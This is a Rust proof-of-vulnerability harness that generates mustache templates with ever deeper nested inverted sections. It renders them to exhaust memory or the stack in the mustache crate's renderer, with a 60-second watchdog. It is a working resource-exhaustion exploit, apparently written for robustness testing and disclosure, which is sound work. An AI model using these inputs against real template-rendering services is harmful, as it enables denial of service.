// PoV: mustache / render — nested inverted `{{^a}} … {{/a}}` rendered with empty data — render recursion per level
// Amplifier: nested inverted `{{^a}} … {{/a}}` rendered with empty data — render recursion per level
// Expected terminal signal: out-of-memory.
//
//   cargo run --release --bin pov-02-render        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    let mut s = String::new();
    for _ in 0..n {
        s.push_str("{{^a}}");
    }
    s.push('x');
    for _ in 0..n {
        s.push_str("{{/a}}");
    }
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    let Ok(text) = std::str::from_utf8(data) else {
        return Err("not utf-8".to_string());
    };
    let t = match mustache::compile_str(text) {
        Ok(t) => t,
        Err(e) => return Err(format!("{e:?}")),
    };
    let ctx: std::collections::HashMap<String, String> = std::collections::HashMap::new();
    let mut out: Vec<u8> = Vec::new();
    match t.render(&mut out, &ctx) {
        Ok(()) => Ok(()),
        Err(e) => Err(format!("{e:?}")),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
